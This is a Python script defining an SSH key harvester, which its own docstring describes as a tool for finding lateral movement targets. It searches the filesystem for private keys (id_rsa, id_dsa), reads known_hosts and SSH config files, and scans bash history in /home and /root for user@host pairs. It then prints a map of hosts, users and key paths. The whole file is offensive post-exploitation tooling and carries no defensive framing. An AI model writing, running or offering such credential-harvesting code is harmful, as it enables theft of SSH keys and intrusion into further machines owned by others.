import os
import re
import subprocess

class SshKeyHarvester:
    """
    Gathers SSH keys, known hosts, and bash history to identify potential lateral movement targets.
    """

    def __init__(self):
        self.potential_targets = {}

    def run_command(self, command):
        """Runs a command and returns its output."""
        try:
            result = subprocess.run(command, capture_output=True, text=True, shell=True)
            return result.stdout.strip().split('\\n')
        except Exception:
            return []

    def find_private_keys(self):
        """Finds all id_rsa and id_dsa keys."""
        return self.run_command("find / -maxdepth 3 -name 'id_rsa' -o -name 'id_dsa' 2>/dev/null")

    def parse_ssh_configs(self):
        """Parses SSH config and known_hosts files."""
        config_files = self.run_command("find / -maxdepth 3 -name 'known_hosts' -o -name 'config' 2>/dev/null")
        for config_file in config_files:
            if not config_file:
                continue
            try:
                with open(config_file, 'r') as f:
                    for line in f:
                        # Simple regex to find hostnames/IPs
                        match = re.search(r'^[\\s,]*([a-zA-Z0-9.-]+)', line)
                        if match:
                            host = match.group(1)
                            if host not in self.potential_targets:
                                self.potential_targets[host] = {'users': set(), 'keys': set()}
            except Exception:
                continue

    def parse_bash_history(self):
        """Parses bash history for ssh commands."""
        history_files = self.run_command("find /home /root -name '.bash_history' 2>/dev/null")
        for history_file in history_files:
            if not history_file:
                continue
            try:
                with open(history_file, 'r') as f:
                    for line in f:
                        if 'ssh' in line:
                            # Regex to find user@host
                            match = re.search(r'ssh\s+([a-zA-Z0-9_-]+)@([a-zA-Z0-9.-]+)', line)
                            if match:
                                user, host = match.groups()
                                if host in self.potential_targets:
                                    self.potential_targets[host]['users'].add(user)
            except Exception:
                continue

    def harvest(self):
        """
        Runs all harvesting methods and returns a structured list of targets.
        """
        keys = self.find_private_keys()
        self.parse_ssh_configs()
        self.parse_bash_history()

        # Add all found keys to all targets
        for host_info in self.potential_targets.values():
            for key in keys:
                host_info['keys'].add(key)

        return self.potential_targets

if __name__ == '__main__':
    harvester = SshKeyHarvester()
    targets = harvester.harvest()
    import json
    print(json.dumps(targets, indent=4, default=list))
